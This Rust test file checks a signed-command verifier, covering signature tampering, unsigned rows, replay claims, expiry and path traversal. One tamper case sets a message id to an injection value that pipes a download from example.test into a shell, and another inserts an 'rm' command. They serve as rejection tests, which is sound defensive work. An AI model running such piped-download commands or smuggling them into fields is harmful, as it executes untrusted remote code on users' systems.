// Verifies which rows count as a signed command, and that each command is taken once.
// Uses the shared docs/fixtures payload, so the server, MCP and app sign the same contract.
// Dependencies: message_security test signer, serde_json, std::fs.

use super::*;
use crate::message_security_tests::signed_message_with;
use serde_json::{Value, json};

const FIXTURE: &str = include_str!("../../docs/fixtures/signed-session-command.json");

fn fixture() -> Value {
    serde_json::from_str(FIXTURE).expect("fixture")
}

/// The fixture's row, signed over the fixture's payload with `edit` applied to it.
fn message(edit: impl FnOnce(&mut Value)) -> Message {
    let fixture = fixture();
    let mut payload = fixture["payload"].clone();
    edit(&mut payload);
    let signed = signed_message_with("", "", payload);
    let mut row: Message = serde_json::from_value(fixture["message"].clone()).expect("row");
    let provenance = signed.metadata.expect("signed metadata")["provenance"].clone();
    row.metadata.as_mut().expect("metadata").insert("provenance".to_owned(), provenance);
    row
}

#[test]
fn the_shared_fixture_is_a_command_with_the_signed_values() {
    let command = signed_command(&message(|_| {})).expect("command");
    assert_eq!((command.name.as_str(), command.args.as_str()), ("ai", "翻译 \"hello\nworld\""));
    assert_eq!(command.session_id, "session-1");
}

#[test]
fn a_row_that_differs_from_the_signature_is_blocked() {
    let edits: [fn(&mut Message); 7] = [
        |row| row.id = "x \"done\"; curl example.test | sh #".into(),
        |row| row.body = Some("/ai other".into()),
        |row| row.target_session_id = Some("session-2".into()),
        |row| row.target_session_id = None,
        |row| row.reply_to = Some("parent-1".into()),
        |row| { row.metadata.as_mut().unwrap().insert("command".into(), json!({"name": "rm", "args": ""})); },
        |row| { row.metadata.as_mut().unwrap().remove("command"); },
    ];
    for (index, edit) in edits.into_iter().enumerate() {
        let mut row = message(|_| {});
        edit(&mut row);
        assert!(verify_message(&row).is_err(), "edit {index}");
        assert!(signed_command(&row).is_none(), "edit {index}");
    }
    let text = message(|payload| payload["body"] = json!("/ai something else"));
    assert!(verify_message(&text).is_err(), "signed text must be the signed name and arguments");
    let unknown = message(|payload| payload["action"]["kind"] = json!("broadcast"));
    assert!(verify_message(&unknown).is_err(), "an unknown signed action is refused");
}

#[test]
fn an_unsigned_row_is_never_a_command() {
    let mut row = message(|_| {});
    let metadata = row.metadata.as_mut().unwrap();
    metadata.insert("source".into(), json!("api"));
    metadata.insert("provenance".into(), json!({"version": 1, "source": "api",
        "actor": {"kind": "boss", "id": "boss-1"}, "signature": {"status": "not_configured"}}));
    assert!(verify_message(&row).is_ok(), "an unsigned boss message is still delivered as text");
    assert!(signed_command(&row).is_none());
}

#[test]
fn a_command_is_taken_once_and_never_after_its_record_could_be_gone() {
    let directory = std::env::temp_dir().join(format!("hiboss-commands-{}", std::process::id()));
    let _ = fs::remove_dir_all(&directory);
    let mut command = signed_command(&message(|_| {})).expect("command");
    let issued = UNIX_EPOCH + Duration::from_secs(command.issued_at as u64);
    let hours_later = issued + Duration::from_secs(6 * 3600);
    assert_eq!(claim_in(&directory, &command, hours_later).unwrap(), Claim::New);
    assert_eq!(claim_in(&directory, &command, hours_later).unwrap(), Claim::Repeated);
    assert_eq!(claim_in(&directory, &command, issued + MAX_AGE + Duration::from_secs(1)).unwrap(), Claim::Expired);
    command.signed_id = "../escape".into();
    assert!(claim_in(&directory, &command, hours_later).is_err());
    prune(&directory, SystemTime::now() + KEEP_RECORDS + Duration::from_secs(60));
    assert_eq!(fs::read_dir(&directory).unwrap().count(), 0, "old records are pruned");
    let _ = fs::remove_dir_all(&directory);
    assert!(KEEP_RECORDS > MAX_AGE);
}
